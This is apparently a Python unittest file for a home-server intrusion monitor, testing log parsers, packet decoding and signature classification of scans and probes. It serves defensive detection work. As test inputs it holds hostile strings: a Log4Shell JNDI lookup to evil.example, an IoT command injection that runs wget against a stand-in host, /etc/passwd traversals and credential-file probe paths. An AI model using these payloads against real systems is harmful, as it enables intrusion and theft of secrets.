from datetime import datetime, timedelta, timezone
import base64
from contextlib import closing
import hashlib
import ipaddress
import json
import re
from pathlib import Path
import struct
import sqlite3
import tempfile
import time
import unittest
from unittest.mock import Mock, patch
from urllib.error import HTTPError, URLError
from urllib.parse import parse_qsl

import maxminddb

import io
from abuseipdb import REPORT_DELAY, AbuseIPDB
from capture import Tracker, bpf, decode, identify, interface_networks
from collector import Collector, Geo, Store, window
from common import Client, UpstreamError
from events import (KINDS, MEDIA, PORTS, PROTOCOLS, SEVERITIES, SEVERITY, TECHNIQUES, home_networks, kinds_at_least, ordinary, parse_authelia,
                    parse_endlessh, parse_fail2ban, parse_flow, parse_forgejo_ssh, parse_hytale, parse_npm, parse_plex,
                    parse_plex_done, parse_ssh, refine, traffic_origin)
from rdns import ReverseDNS, known, lookup
from server import API, NANO, RETYPE, BadRequest, described, event_query, labelled, parameters, poll_windows, reputation_match, retyped
from signatures import SIGNATURES, TEMPLATES, classify
from ssh_keys import SSHKeys
from networks import FEEDS, Networks
from update_intelligence import ranges, refresh_prefixes


IP = "8.8.8.8"


def npm_line(path="/.env", status=404, stamp=None, method="GET", agent="UA", host="example.test"):
    stamp = stamp or datetime.now(timezone.utc).strftime("%d/%b/%Y:%H:%M:%S %z")
    return (f'[{stamp}] - {status} {status} - {method} https {host} "{path}" [Client {IP}] [Length 0] [Gzip -] '
            f'[Sent-to app] "{agent}" "-"')


class ParserTests(unittest.TestCase):
    def test_endlessh_lifecycle_and_internal_healthchecks(self):
        opened = parse_endlessh(f"I1124 client.go:75] ACCEPT host={IP} port=50124 n=2/4096", 100)
        closed = parse_endlessh(f"CLOSE host={IP} port=50124 time=13.009 bytes=174", 113)
        self.assertEqual(opened["port"], 22)
        self.assertEqual(closed["duration"], 13.009)
        self.assertEqual(closed["sourcePort"], opened["sourcePort"])
        self.assertIsNone(parse_endlessh("ACCEPT host=172.20.0.1 port=35644 n=1/4096", 100))

    def test_auth_failure_not_an_authorization_redirect(self):
        line = f'time="2026-11-24T17:35:38Z" level=error msg="Unsuccessful 1FA authentication attempt by user \'example\'" remote_ip={IP}'
        item = parse_authelia(line, 100)
        self.assertEqual((item["user"], item["factor"]), ("example", "1FA"))
        item = parse_authelia(json.dumps({"msg": "Unsuccessful TOTP authentication attempt by user 'example'", "remote_ip": "::ffff:8.8.8.8"}), 100)
        self.assertEqual((item["ip"], item["factor"]), (IP, "TOTP"))
        self.assertIsNone(parse_authelia(f'msg="Access is not authorized, responding with status code 401" remote_ip={IP}', 100))
        self.assertIsNone(parse_authelia('msg="unterminated', 100))

    def test_key_only_ssh_and_ban_classification(self):
        item = parse_ssh(f"Failed publickey for invalid user guest from {IP} port 1234 ssh2", 100)
        self.assertEqual((item["user"], item["kind"]), ("guest", "ssh_failure"))
        self.assertIsNotNone(parse_ssh(f"Invalid user test from {IP} port 1234", 100))
        accepted = parse_ssh(f"Accepted publickey for admin from {IP} port 1234 ssh2: ED25519 SHA256:abc123", 100)
        self.assertEqual((accepted["verdict"], accepted["user"], accepted["keyFingerprint"]),
                         ("accepted", "admin", "SHA256:abc123"))
        incomplete = parse_ssh(f"Connection closed by invalid user guest {IP} port 1234 [preauth]", 100)
        self.assertEqual((incomplete["kind"], incomplete["authMethod"]), ("ssh_disconnect", "unknown"))
        self.assertEqual(item["rejectionReason"], "Username does not exist; authentication rejected")
        self.assertEqual(parse_fail2ban(f"[sshd] Ban {IP}", 100)["verdict"], "blocked")
        self.assertIsNone(parse_fail2ban(f"[sshd] Unban {IP}", 100))

    def test_exact_ssh_rejection_reasons_without_guessing_a_password(self):
        unknown = parse_ssh(f"Invalid user root123 from {IP} port 1234", 100)
        rejected = parse_ssh(f"Failed publickey for admin from {IP} port 1234 ssh2", 100)
        limited = parse_ssh(f"error: maximum authentication attempts exceeded for invalid user guest from {IP} port 1234 ssh2 [preauth]", 100)
        self.assertEqual(unknown["authMethod"], "unknown")
        self.assertEqual(rejected["rejectionReason"], "Public key rejected")
        self.assertEqual(limited["rejectionReason"], "Maximum authentication attempts exceeded")
        self.assertIsNone(parse_ssh(f"Accepted key ED25519 SHA256:abc123 found at /etc/ssh/authorized_keys.d/admin:3", 100))

    def test_npm_classifies_evidence_without_leaking_queries(self):
        item = parse_npm(npm_line("/.env?password=hunter2"))
        self.assertEqual(item["path"], "/.env")
        self.assertNotIn("hunter2", json.dumps(item))
        self.assertEqual(item["verdict"], "suspected")
        self.assertEqual(parse_npm(npm_line().replace("GET https", "GET http"))["port"], 80)
        self.assertEqual(parse_npm(npm_line("/ordinary-page", 401))["kind"], "http_denied")
        self.assertIsNone(parse_npm(npm_line("/ordinary-page", 404)))
        self.assertIsNone(parse_npm(npm_line("/ordinary-page", 200)))
        self.assertEqual(parse_npm(npm_line("/%252e%252e/etc/passwd"))["kind"], "http_probe")
        for path in ("/.aws/credentials", "/staging/phpinfo.php", "/_profiler/phpinfo", "/wp-config.php.bak",
                     "/.docker/config.json", "/backup.sql.gz", "/vendor/composer/installed.json", "/.ssh/id_rsa"):
            self.assertEqual(parse_npm(npm_line(path, 404))["kind"], "http_probe", path)
        # Forgejo serves repository files, and the wiki and Nextcloud are PHP.
        for path in ("/danteb/homeserver/raw/commit/abc/pi/sqlite-migrations/0001_init.sql", "/index.php",
                     "/index.php/core/preview", "/docker/.dockerignore"):
            self.assertIsNone(parse_npm(npm_line(path, 200)), path)
        self.assertIsNone(parse_npm(npm_line().replace(IP, "192.168.1.1")))

    def test_flow_is_not_called_an_attack(self):
        item = parse_flow(json.dumps({"schema": "attacks-flow-v1", "ip": IP, "port": 36676,
                                     "sourcePort": 1234, "protocol": "tcp"}), 100)
        self.assertEqual((item["type"], item["verdict"]), ("minecraft", "unclassified"))
        self.assertNotIn("technique", item, "a flow from before protocol labels stays unclassified")
        self.assertIsNone(parse_flow('{"schema":"attacks-flow-v1","ip":"127.0.0.1","port":36676}', 100))

    def test_flow_labels_say_what_a_connection_was(self):
        def flow(port=36676, protocol="tcp", **labels):
            return parse_flow(json.dumps({"schema": "attacks-flow-v1", "ip": IP, "port": port, "sourcePort": 1234,
                                          "protocol": protocol, "at": 95.5, **labels}), 100)
        cases = [
            ({"handshake": "data", "payload": "minecraft-status", "gameVersion": 767}, ("game_ping", "server-ping", "minecraft")),
            ({"handshake": "data", "payload": "minecraft-login"}, ("game_join", "join", "minecraft")),
            ({"handshake": "data", "payload": "minecraft-login", "exploit": "log4shell"}, ("game_exploit", "exploit", "minecraft")),
            ({"handshake": "data", "payload": "http"}, ("port_scan", "wrong-protocol", "minecraft")),
            ({"handshake": "reset", "syn": "raw"}, ("port_scan", "syn-scan", "minecraft")),
            ({"handshake": "silent", "syn": "os"}, ("service_connection", "connect", "minecraft")),
            ({"port": 32400, "handshake": "data", "payload": "tls"}, ("service_connection", None, "plex")),
            ({"port": 32400, "handshake": "data", "payload": "minecraft-status"}, ("port_scan", "wrong-protocol", "plex")),
            ({"port": 28, "handshake": "unanswered", "syn": "os"}, ("ssh_probe", "syn-scan", "ssh")),
            ({"port": 36681, "handshake": "data", "payload": "minecraft-status"}, ("port_scan", "port-scan", "minecraft")),
            ({"port": 36676, "protocol": "udp", "payload": "minecraft-query"}, ("game_ping", "server-ping", "minecraft")),
            ({"port": 5205, "protocol": "udp", "payload": "quic"}, ("service_connection", None, "hytale")),
            ({"port": 5205, "protocol": "udp", "payload": "dns"}, ("port_scan", "wrong-protocol", "hytale")),
            # A status tool's own format is not a wrong protocol: only recognised foreign ones are.
            ({"port": 5205, "protocol": "udp", "payload": "binary"}, ("service_connection", None, "hytale")),
            ({"port": 5205, "protocol": "udp", "payload": "hyquery"}, ("game_ping", "server-ping", "hytale")),
            ({"port": 5205, "protocol": "udp", "payload": "onequery"}, ("game_ping", "server-ping", "hytale")),
            ({"port": 5205, "handshake": "unanswered", "syn": "os"}, ("port_scan", "port-scan", "hytale")),
            ({"port": 7778, "protocol": "udp", "payload": "satisfactory-query"}, ("game_ping", "server-ping", "satisfactory")),
            ({"port": 7778, "protocol": "udp", "payload": "a2s"}, ("game_ping", "server-ping", "satisfactory")),
            ({"port": 3478, "protocol": "udp", "payload": "dns"}, ("port_scan", "wrong-protocol", "calls")),
            ({"port": 49160, "protocol": "udp", "payload": "snmp"}, ("port_scan", "wrong-protocol", "calls")),
            ({"port": 3478, "handshake": "data", "payload": "http"}, ("port_scan", "wrong-protocol", "calls")),
            ({"port": 7881, "handshake": "reset", "syn": "raw"}, ("port_scan", "syn-scan", "calls")),
            ({"port": 5349, "handshake": "silent", "syn": "os"}, ("service_connection", "connect", "calls")),
        ]
        for labels, expected in cases:
            item = flow(**labels)
            self.assertEqual((item["kind"], item.get("technique"), item["type"]), expected, labels)
            self.assertEqual(item["timestamp"], 95.5, "the SYN's time, not when the connection settled")
        self.assertIn("HTTP", flow(handshake="data", payload="http")["reason"])
        self.assertEqual(flow(handshake="data", payload="minecraft-login", exploit="log4shell")["cves"], "CVE-2021-44228,CVE-2021-45046")
        forged = flow(handshake="nope", payload="<script>", gameVersion="1", gameAddress="x", scanner="evil")
        self.assertEqual({key for key in forged if key in ("handshake", "payload", "gameVersion", "gameAddress", "scanner")}, set())
        self.assertEqual(flow(at=500)["timestamp"], 100, "an implausible SYN time is ignored")
        self.assertIn("listens only on UDP", flow(port=5205, handshake="unanswered", syn="os")["reason"])
        # A call is someone's conversation: its ordinary traffic is never recorded, from the capture on.
        calls = [{"port": 3478, "protocol": "udp", "payload": "stun"}, {"port": 3478, "handshake": "data", "payload": "stun"},
                 {"port": 3478, "handshake": "data", "payload": "tls"}, {"port": 5349, "handshake": "data", "payload": "tls"},
                 {"port": 7881, "handshake": "data", "payload": "stun"}, {"port": 7890, "protocol": "udp", "payload": "dtls"},
                 {"port": 49160, "protocol": "udp", "payload": "rtp"}, {"port": 49160, "protocol": "udp", "payload": "turn-channel"},
                 {"port": 49160, "protocol": "udp", "payload": "binary"}, {"port": 3478, "handshake": "data", "payload": "binary"}]
        for labels in calls:
            self.assertIsNone(flow(**labels), labels)
            self.assertTrue(ordinary({"protocol": "tcp", **labels}), labels)
        self.assertFalse(ordinary({"port": 3478, "protocol": "udp", "payload": "dns"}))
        self.assertFalse(ordinary({"port": 5205, "protocol": "udp", "payload": "binary"}), "only call ports are quiet")
        # Answers to this server's own requests land on its outgoing ports, some of them forwarded.
        self.assertIsNone(flow(port=36676, protocol="udp", sourcePort=53), "a DNS reply is not a Minecraft contact")
        self.assertIsNone(flow(port=36681, protocol="udp", sourcePort=443), "nor a QUIC reply a port scan")
        self.assertEqual(flow(port=36681, protocol="udp", sourcePort=40000)["kind"], "port_scan")
        self.assertEqual(flow(port=5205, protocol="udp", sourcePort=53, payload="dns")["kind"], "port_scan",
                         "below the outgoing range, a datagram from port 53 is no reply")

    def test_web_requests_are_classified_with_query_and_agent_but_keep_neither_query(self):
        item = parse_npm(npm_line("/index.php?s=/index/\\think\\app/invokefunction&function=call_user_func_array",
                                  agent="Mozilla/5.0 zgrab/0.x"))
        self.assertEqual((item["kind"], item["technique"], item["cves"], item["path"]),
                         ("http_probe", "exploit", "CVE-2018-25270,CVE-2019-9082", "/index.php"))
        self.assertEqual((item["userAgent"], item["tool"]), ("Mozilla/5.0 zgrab/0.x", "ZGrab"))
        self.assertNotIn("call_user_func_array", json.dumps(item))
        self.assertEqual(parse_npm(npm_line("/?x=${jndi:ldap://a/b}"))["signature"], "log4shell")
        self.assertEqual(parse_npm(npm_line("/", 404, agent="${jndi:ldap://a/b}"))["cves"], "CVE-2021-44228,CVE-2021-45046")
        self.assertEqual(parse_npm(npm_line("/.env"))["technique"], "secrets")
        self.assertEqual(parse_npm(npm_line("/wp-content/plugins/hippoo/readme.txt"))["technique"], "exploit")
        self.assertEqual(parse_npm(npm_line("/solr/admin/info/system", 200))["kind"], "http_recon")
        self.assertEqual(parse_npm(npm_line("/robots.txt", 403))["technique"], "crawler")
        self.assertIsNone(parse_npm(npm_line("/robots.txt", 404)), "crawler files alone are not events")
        # The CVE path table only applies when nothing here served the request.
        self.assertEqual(parse_npm(npm_line("/login/hostinfo.cgi", 404))["cves"], "CVE-2024-54763")
        self.assertIsNone(parse_npm(npm_line("/api/v1/repos/search?limit=1", 200, host="git.example.test")))
        self.assertIsNone(parse_npm(npm_line("/login/hostinfo.cgi", 200)))
        self.assertEqual(parse_npm(npm_line("/mcp", 401, host="mcp-tcad.example.test"))["kind"], "http_denied")

    def test_default_site_lines_are_summarised_signature_matches(self):
        stamp = datetime.now(timezone.utc).strftime("%d/%b/%Y:%H:%M:%S %z")
        line = f'{IP} - - [{stamp}] "GET /.git/config HTTP/1.1" 404 153 "-" "Mozilla/5.0"'
        item = parse_npm(line)
        self.assertEqual((item["kind"], item["service"], item["technique"], item["status"]),
                         ("http_probe", "NPM default site", "secrets", 404))
        self.assertNotIn("host", item)
        self.assertTrue(item["throttle"].startswith(f"default:{IP}:secrets-vcs:"))
        self.assertIsNone(parse_npm(line.replace("/.git/config", "/")), "an unclassified request by IP is not an event")
        self.assertIsNone(parse_npm(line.replace(IP, "192.168.1.5")))

    def test_redirection_hosts_are_read_as_unserved(self):
        stamp = datetime.now(timezone.utc).strftime("%d/%b/%Y:%H:%M:%S %z")
        line = (f'[{stamp}] 301 - GET https danteb.com "/@fs/.env" [Client {IP}] [Length 166] [Gzip -] '
                '"Mozilla/5.0 (Windows NT 10.0)" "-"')
        item = parse_npm(line)
        self.assertEqual((item["kind"], item["technique"], item["host"], item["status"]),
                         ("http_probe", "exploit", "danteb.com", 301))
        self.assertIn("CVE-2025-30208", item["cves"], "a redirect serves nothing, so the CVE table applies")
        self.assertTrue(item["throttle"].startswith(f"redirect:{IP}:"))
        self.assertIsNone(parse_npm(line.replace("/@fs/.env", "/")))
        self.assertNotIn("throttle", parse_npm(npm_line("/.env")), "proxy hosts are not summarised")

    def test_old_iot_flaws_carry_their_late_cves(self):
        for method, path, cve in (("GET", "/shell?cd+/tmp;wget+http://x/a", "CVE-2016-20016"),
                                  ("GET", "/setup.cgi?next_file=netgear.cfg&todo=syscmd&cmd=x", "CVE-2024-12847"),
                                  ("POST", "/tmUnblock.cgi", "CVE-2025-34037")):
            found = classify(method, path, served=False)
            self.assertEqual((found.technique, found.cves), ("exploit", (cve,)), path)
        made_up = classify("GET", "/wp-content/plugins/plugins/cache.php", served=False)
        self.assertEqual((made_up.technique, made_up.cves), ("webshell", ()), "no known plugin flaw, so not an exploit")

    def test_public_repo_file_pages_on_forgejo_are_not_secrets_hunting(self):
        page = "/danteb/homeserver/src/commit/0123abc/docker/docker-compose.yml"
        self.assertIsNone(classify("GET", page, "git.danteb.com"))
        self.assertIsNone(classify("GET", "/danteb/homeserver/raw/branch/main/.env.example", "git.danteb.com"))
        self.assertEqual(classify("GET", page, "git.danteb.com", served=False).technique, "secrets", "not served")
        self.assertEqual(classify("GET", page, "cloud.danteb.com").technique, "secrets", "other hosts")
        self.assertEqual(classify("GET", "/docker-compose.yml", "git.danteb.com").technique, "secrets", "not a repo page")
        self.assertEqual(classify("GET", "/danteb/homeserver/src/branch/main/../../etc/passwd", "git.danteb.com").technique,
                         "traversal", "only secrets hunting is excused")

    def test_signatures_prefer_specific_families_to_the_cve_table(self):
        for path, technique in (("/info.php", "exposure"), ("/../../etc/passwd", "traversal"), ("//.env", "secrets"),
                                ("/wp-json/wp/v2/posts", "fingerprint"), ("/jmx-console/", "exploit"),
                                ("/cgi-bin/cgi-bin/cgi-bin/cache.php", "webshell"), ("/wp-includes/x/wp-login.php", "webshell"),
                                ("/wp-login.php", "login"), ("/blog/wp-login.php", "login"), ("/@fs/etc/passwd?raw??", "exploit")):
            self.assertEqual(classify("GET", path, served=False).technique, technique, path)
        self.assertEqual(classify("GET", "/@fs/etc/passwd?raw??").cves, ("CVE-2025-30208",))
        self.assertEqual(classify("GET", "/device.rsp?opt=user&cmd=list").cves, ("CVE-2018-9995",))
        self.assertEqual(classify("GET", "/cgi-bin/.%2e/.%2e/etc/passwd").cves, ("CVE-2021-41773",))
        self.assertEqual(classify("GET", "/icons/.%%32%65/.%%32%65/etc/passwd").cves, ("CVE-2021-42013",))
        self.assertIsNone(classify("GET", "/mcp", host="mcp-tcad.example.test"))
        self.assertEqual(len({item.id for item in SIGNATURES}), len(SIGNATURES))
        self.assertTrue(TEMPLATES.load() and TEMPLATES.commit)

    def test_forgejo_ssh_reuses_ssh_kinds_but_only_for_bare_sshd_lines(self):
        denied = parse_forgejo_ssh(f"User root from {IP} not allowed because not listed in AllowUsers", 100)
        self.assertEqual((denied["kind"], denied["service"], denied["port"], denied["type"]),
                         ("ssh_failure", "Forgejo SSH", 2222, "git"))
        self.assertEqual(parse_forgejo_ssh(f"Timeout before authentication for connection from {IP} to 192.168.128.52, pid = 9", 100)["kind"],
                         "ssh_disconnect")
        self.assertEqual(parse_forgejo_ssh(f"Unable to negotiate with {IP} port 5000: no matching key exchange method found.", 100)["kind"],
                         "ssh_probe")
        self.assertEqual(parse_forgejo_ssh(f"Connection reset by {IP} port 54741 [preauth]", 100)["kind"], "ssh_disconnect")
        # Application log lines can echo attacker-chosen text, and post-auth closes are routine.
        self.assertIsNone(parse_forgejo_ssh(f"2026/11/24 router: Failed login from {IP} port 22", 100))
        self.assertIsNone(parse_forgejo_ssh(f"Connection closed by {IP} port 5000", 100))
        host = parse_ssh(f"User root from {IP} not allowed because none of user's groups are listed in AllowGroups", 100)
        self.assertEqual((host["service"], host["port"], host["kind"]), ("SSH", 28, "ssh_failure"))

    def test_hytale_rejection_keeps_only_network_facts(self):
        line = ("[2026/11/24 21:45:51   INFO] [Hytale] Disconnecting QuicConnectionAddress{connId=1a2b} "
                f"(/{IP}:50000, streamId=0) (SNI: danteb.com) with the message: client.general.disconnect.invalidIdentityToken")
        item = parse_hytale(line, 100)
        self.assertEqual((item["kind"], item["service"], item["port"], item["protocol"], item["sni"]),
                         ("hytale_rejected", "Hytale", 5205, "udp", "danteb.com"))
        self.assertEqual(item["sourcePort"], 50000)
        self.assertIsNone(parse_hytale(line.replace("invalidIdentityToken", "other"), 100))
        self.assertIsNone(parse_hytale(line.replace(IP, "172.20.0.1"), 100))
        self.assertIsNone(parse_hytale("Playing(player=Alice) null (null, streamId=0)", 100))

    def test_plex_requests_are_classified_without_tokens_queries_or_accounts(self):
        def plex(request, flags=""):
            return parse_plex(f"Nov 24, 2026 09:56:57.701 [134702459300664] DEBUG - Request: [{IP}:55314 (WAN)] "
                              f"{request} (6 live) #74fa2 TLS GZIP{flags}")
        client = plex("GET /library/sections?X-Plex-Token=secret", " Signed-in Token (alice)")
        self.assertEqual(client["kind"], "plex_client")
        self.assertNotIn("alice", json.dumps(client))
        self.assertNotIn("secret", json.dumps(client))
        self.assertNotIn("path", client)
        self.assertEqual(plex("GET /identity")["kind"], "plex_public")
        stream = plex("GET /video/:/transcode/universal/session/0a1b2c3d-1111-2222-3333-444455556666/base/12.ts")
        self.assertEqual((stream["kind"], stream["path"]), ("plex_public", "/video/:/transcode/universal/session/[session]"))
        for request in ("GET /", "HEAD /", "GET /mcp", "GET /robots.txt", "PRI *"):
            self.assertIn(plex(request)["kind"], ("plex_probe", "http_recon"), request)
        self.assertEqual(plex("GET /")["kind"], "plex_probe")
        self.assertEqual((plex("PRI *")["kind"], plex("PRI *")["technique"]), ("http_recon", "scanner"))
        self.assertEqual(plex("GET /.env?x=secret")["path"], "/.env")
        traversal = plex("GET /..%2F..%2F..%2Fetc%2Fpasswd")
        self.assertEqual((traversal["kind"], traversal["type"], traversal["technique"]), ("http_probe", "plex", "traversal"))
        timeline = plex("GET /player/timeline/subscribe?protocol=http%3A%2F%2Fevil.example&port=80")
        self.assertEqual((timeline["kind"], timeline["cves"]), ("http_probe", "CVE-2026-96652"))
        self.assertNotIn("evil", json.dumps(timeline))
        # A token doesn't excuse Plex2Shell's later, authenticated steps.
        stolen = plex("PUT /:/prefs?TranscoderH264Options=dump-yuv", " Signed-in Token (owner)")
        self.assertEqual((stolen["kind"], stolen["cves"]), ("http_probe", "CVE-2026-96656"))
        self.assertNotIn("owner", json.dumps(stolen))
        self.assertEqual(plex("OPTIONS /:/timeline")["kind"], "plex_public", "a browser's CORS preflight")
        self.assertEqual(plex("GET /login/hostinfo.cgi")["cves"], "CVE-2024-54763")
        self.assertEqual(plex("GET /")["requestId"], "74fa2")
        self.assertEqual(parse_plex_done("Dec 11, 2026 13:39:58.294 [1] DEBUG - Completed: [8.8.8.8:49658] 400 GET "
                                         "/..%2F..%2Fetc%2Fpasswd (5 live) #6ed54 0ms 265 bytes"), ("6ed54", 400))
        for source in ("LAN", "Loopback"):
            self.assertIsNone(parse_plex(f"Nov 24, 2026 09:56:57.701 [1] DEBUG - Request: [{IP}:1 ({source})] GET / (6 live) #a"))
        self.assertIsNone(parse_plex("Nov 24, 2026 09:56:57.701 [1] DEBUG - Request: [192.168.1.5:1 (WAN)] GET / (6 live) #a"))
        # Local log time is converted using the configured zone.
        chicago = parse_plex("Jun 01, 2026 12:00:00.000 [1] DEBUG - Request: [8.8.8.8:1 (WAN)] GET / (1 live) #a",
                             timezone(timedelta(hours=-5)))
        self.assertEqual(chicago["timestamp"], datetime(2026, 6, 1, 17, tzinfo=timezone.utc).timestamp())

    def test_aws_identity_checks_are_retagged_as_probable_reachability(self):
        item = parse_plex(f"Nov 24, 2026 09:56:57.701 [1] DEBUG - Request: [{IP}:1 (WAN)] GET /identity (1 live) #a")
        self.assertEqual(refine({**item, "networkProvider": "AWS"})["kind"], "plex_reachability")
        self.assertEqual(refine({**item, "networkProvider": "Google Cloud"})["kind"], "plex_public")
        self.assertEqual(refine(item)["kind"], "plex_public")

    def test_severity_is_total_and_ordered(self):
        self.assertEqual(set(SEVERITY), set(KINDS))
        self.assertTrue(set(SEVERITY.values()) <= set(SEVERITIES))
        self.assertIn("ssh_failure", kinds_at_least("high"))
        self.assertNotIn("plex_probe", kinds_at_least("high"))
        self.assertEqual(kinds_at_least("critical"), ["ssh_accepted_unknown"])
        self.assertIn("plex_probe", kinds_at_least("suspicious"))


def ethernet(ipv6=False, udp=False, port=36676, flags=2, fragment=False, extension=False, payload=b"", options=b"",
             ip_id=0, pad=0, source_port=2345):
    source = ipaddress.ip_address("2001:4860:4860::8888" if ipv6 else IP).packed
    if udp:
        transport = struct.pack("!HHHH", source_port, port, 8 + len(payload), 0) + payload
    else:
        length = 20 + len(options)
        transport = struct.pack("!HHIIBBHHH", source_port, port, 1000, 0, (length // 4) << 4, flags, 64240, 0, 0) + options + payload
    protocol = 17 if udp else 6
    if ipv6:
        extra = bytes([protocol, 0]) + bytes(6) if extension else b""
        header = (bytes([0x60, 0, 0, 0]) + struct.pack("!H", len(extra) + len(transport))
                  + bytes([0 if extension else protocol, 64]) + source + bytes(16) + extra)
    else:
        header = (bytes([0x45, 0]) + struct.pack("!HH", 20 + len(transport), ip_id)
                  + bytes([0, 1 if fragment else 0, 64, protocol, 0, 0]) + source + bytes(4))
    # Ethernet pads short frames; the padding must never read as payload.
    return bytes(12) + (b"\x86\xdd" if ipv6 else b"\x08\x00") + header + transport + bytes(pad)


# A Linux SYN's options: MSS, SACK permitted, timestamps, NOP, window scale.
OS_OPTIONS = bytes.fromhex("020405b4" "0402" "080a0000000000000000" "01" "030307")


def varint(value):
    out = b""
    while True:
        byte, value = value & 0x7F, value >> 7
        out += bytes([byte | (0x80 if value else 0)])
        if not value:
            return out


def minecraft(state, host="cities.danteb.com", version=767, name=None):
    body = varint(0) + varint(version) + varint(len(host)) + host.encode() + struct.pack("!H", 36676) + varint(state)
    data = varint(len(body)) + body
    if name is not None:
        login = varint(0) + varint(len(name)) + name.encode() + bytes(16)
        data += varint(len(login)) + login
    return data


class CaptureTests(unittest.TestCase):
    def test_own_networks_follow_only_usable_uplink_addresses(self):
        content = (
            "20014860000100000000000000000001 02 40 00 80 bond0\n"
            "20014860000100000000000000000002 02 40 00 80 bond0\n"
            "20014860000200000000000000000001 02 40 00 40 bond0\n"
            "20014860000300000000000000000001 02 40 00 80 other0\n"
            "fd000000000000000000000000000001 02 40 00 80 bond0\n"
        )
        networks = interface_networks(content, "bond0")
        self.assertEqual(networks, ["2001:4860:1::/64"])
        heartbeat = parse_flow(json.dumps({"schema": "attacks-flow-v1", "heartbeat": True,
                                          "ownNetworks": networks}), 100)
        self.assertEqual(heartbeat["ownNetworks"], networks)
        for ip in ("192.168.50.2", "100.100.1.2", "127.0.0.1", "fd00::2", "2001:4860:1::abcd"):
            self.assertEqual(traffic_origin(ip, networks), "own")
        self.assertEqual(traffic_origin("2001:4860:2::1", networks), "external")
        self.assertEqual(traffic_origin(IP, networks), "external")
        for invalid in (["::/0"], ["2001:4860::/32"], ["10.0.0.0/8"], "2001:4860:1::/64"):
            with self.assertRaises(ValueError):
                home_networks(invalid)

    def test_decode_reads_headers_and_bounds_payload_by_ip_length(self):
        item = decode(bytearray(ethernet(pad=6)))
        self.assertEqual((item["ip"], item["protocol"], item["flags"], item["payload"]), (IP, "tcp", 2, b""))
        self.assertEqual(decode(ethernet(options=OS_OPTIONS))["options"], (2, 4, 8, 1, 3))
        self.assertIsNone(decode(ethernet(fragment=True)))
        self.assertIsNone(decode(ethernet(port=443)))
        udp = decode(ethernet(ipv6=True, udp=True, port=5205, extension=True, payload=b"\xc0abc"))
        self.assertEqual((udp["protocol"], udp["payload"], udp["size"]), ("udp", b"\xc0abc", 4))
        self.assertIsNone(decode(b"\x00" * 10))
        self.assertIsNone(decode(ethernet(), linktype=113))

    def test_connections_settle_into_one_record_without_payload(self):
        tracker = Tracker()
        segment = lambda now, **values: tracker.segment(decode(ethernet(**values)), now)
        # A raw-packet scanner: no SACK or window-scale options, ZMap's IP ID, then a reset.
        self.assertIsNone(segment(100, ip_id=54321))
        reset = segment(100.1, flags=0x04)
        self.assertEqual({key: reset[key] for key in ("handshake", "syn", "scanner", "at")},
                         {"handshake": "reset", "syn": "raw", "scanner": "ZMap", "at": 100})
        self.assertNotIn("payload", reset)
        # A real client: handshake, then a Minecraft status ping.
        self.assertIsNone(segment(200, options=OS_OPTIONS, source_port=3000))
        self.assertIsNone(segment(200.1, flags=0x10, source_port=3000))
        ping = segment(200.2, flags=0x18, source_port=3000, payload=minecraft(1))
        self.assertEqual({key: ping[key] for key in ("handshake", "syn", "payload", "gameVersion", "gameAddress")},
                         {"handshake": "data", "syn": "os", "payload": "minecraft-status", "gameVersion": 767, "gameAddress": "name"})
        self.assertNotIn("danteb", json.dumps(ping))
        # Silent, closed and unanswered connections settle too.
        segment(300, options=OS_OPTIONS, source_port=4000)
        segment(300.1, flags=0x10, source_port=4000)
        segment(301, options=OS_OPTIONS, source_port=4001)
        segment(302, options=OS_OPTIONS, source_port=4002)
        segment(302.1, flags=0x10, source_port=4002)
        self.assertEqual(segment(302.2, flags=0x11, source_port=4002)["handshake"], "closed")
        self.assertEqual([(record["sourcePort"], record["handshake"]) for record in tracker.expire(309.5)],
                         [(4000, "silent"), (4001, "unanswered")])
        self.assertEqual(tracker.pending, {})
        self.assertIsNone(segment(400, flags=0x10, source_port=5000), "an established flow is not a new connection")

    def test_first_bytes_become_a_label_and_names_are_never_kept(self):
        login = identify(minecraft(2, host="203.0.113.9", name="${jndi:ldap://evil.example/a}"))
        self.assertEqual(login, {"payload": "minecraft-login", "gameVersion": 767, "gameAddress": "ip", "exploit": "log4shell"})
        self.assertEqual(identify(minecraft(2, name="Steve")), {"payload": "minecraft-login", "gameVersion": 767, "gameAddress": "name"})
        self.assertEqual(identify(b"\xfe\x01\xfa\x00\x0b")["payload"], "minecraft-legacy-ping")
        cases = {b"GET / HTTP/1.1\r\n": "http", b"\x16\x03\x01\x02\x00\x01": "tls", b"SSH-2.0-Go\r\n": "ssh",
                 b"OPTIONS sip:nm SIP/2.0\r\n": "sip", b"\r\n\r\n": "blank-lines", b"\x00\x00\x00\x2f\xffSMBr": "smb",
                 b"*1\r\n$4\r\nPING\r\n": "redis", b"JDWP-Handshake": "jdwp", b"hello there": "text", b"\x01\x02\x03": "binary"}
        for data, label in cases.items():
            self.assertEqual(identify(data), {"payload": label}, data)
        raknet = bytes.fromhex("00ffff00fefefefefdfdfdfd12345678")
        udp = {b"\xfe\xfd\x09\x00\x00\x00\x01": "minecraft-query", b"\x01" + bytes(8) + raknet + bytes(8): "bedrock-ping",
               bytes.fromhex("1234010000010000000000000776657273696f6e0462696e640000100003"): "dns"}
        for data, label in udp.items():
            self.assertEqual(identify(data, "udp"), {"payload": label}, data)
        self.assertEqual(identify(b"\xc3" + bytes(40), "udp", 1250), {"payload": "quic"})
        self.assertEqual(set(identify(b"GET /").values()) <= set(PROTOCOLS), True)

    def test_capture_labels_game_queries_and_call_traffic(self):
        binding = bytes.fromhex("000100002112a442") + bytes(12)
        self.assertEqual(identify(binding)["payload"], "stun", "TURN over TCP")
        self.assertEqual(identify(len(binding).to_bytes(2, "big") + binding)["payload"], "stun", "ICE over TCP (RFC 4571)")
        rtcp = bytes([0x83, 0xC9]) + bytes(46)
        udp = {b"HYQUERY\x00\x00": "hyquery", b"HYQUERY2\x00" + bytes(32): "hyquery", b"ONEQUERY\x00": "onequery",
               b"\xff\xff\xff\xffTSource Engine Query\x00": "a2s",
               b"\xd5\xf6\x00\x01" + bytes(range(8)) + b"\x01": "satisfactory-query", binding: "stun",
               b"\x16\xfe\xfd" + bytes(10): "dtls", b"\x17\xfe\xfd" + bytes(10): "dtls",
               b"\x80\x6f\x00\x01" + bytes(20): "binary", b"\x40\x00\x00\x10" + bytes(16): "binary", rtcp: "ntp"}
        for data, label in udp.items():
            self.assertEqual(identify(data, "udp"), {"payload": label}, data)
        # Media guesses apply only on call ports, and never hide a structured probe.
